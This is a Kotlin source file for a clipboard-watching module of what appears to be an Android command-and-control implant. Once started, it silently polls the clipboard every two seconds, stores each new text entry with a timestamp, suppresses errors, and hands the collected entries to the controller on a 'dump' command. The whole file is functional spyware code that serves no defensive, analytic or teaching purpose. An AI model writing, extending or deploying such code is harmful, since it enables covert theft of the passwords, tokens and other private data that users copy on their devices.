package com.c2.implant.modules

import android.content.ClipData
import android.content.ClipboardManager
import android.content.Context
import com.c2.implant.core.J
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.Job
import kotlinx.coroutines.delay
import kotlinx.coroutines.launch
import kotlinx.serialization.json.JsonElement
import kotlinx.serialization.json.JsonObject
import java.util.concurrent.ConcurrentLinkedQueue
import java.util.concurrent.atomic.AtomicBoolean

class ClipboardWatcherModule : Module {
    override val name = "clipboard_watch"

    override suspend fun execute(ctx: Context, args: JsonObject): JsonObject {
        return when (J.str(args, "op") ?: "start") {
            "start" -> { start(ctx); J.obj().put("status", "ok").put("op", "start").build() }
            "stop"  -> { stop();     J.obj().put("status", "ok").put("op", "stop").build() }
            "dump"  -> {
                val arr = mutableListOf<JsonElement>()
                while (true) { arr.add(buffer.poll() ?: break) }
                J.obj().put("status", "ok").put("op", "dump")
                    .putArray("entries", arr).build()
            }
            else -> J.obj().put("status", "error").put("error", "unknown_op").build()
        }
    }

    companion object {
        private val buffer = ConcurrentLinkedQueue<JsonObject>()
        private val running = AtomicBoolean(false)
        private var job: Job? = null

        @Synchronized
        fun start(ctx: Context) {
            if (running.get()) return
            running.set(true)
            val scope = CoroutineScope(Dispatchers.IO)
            job = scope.launch {
                val cm = ctx.applicationContext
                    .getSystemService(Context.CLIPBOARD_SERVICE) as? ClipboardManager
                var last: String? = null
                while (running.get()) {
                    try {
                        if (cm != null && cm.hasPrimaryClip()) {
                            val clip: ClipData? = cm.primaryClip
                            val item = clip?.getItemAt(0)
                            val text = item?.coerceToText(ctx)?.toString()
                            if (text != null && text != last) {
                                last = text
                                buffer.add(J.obj()
                                    .put("ts", System.currentTimeMillis())
                                    .put("text", text).build())
                            }
                        }
                    } catch (_: Throwable) {}
                    delay(2000)
                }
            }
        }

        @Synchronized
        fun stop() {
            running.set(false)
            job?.cancel()
            job = null
        }
    }
}
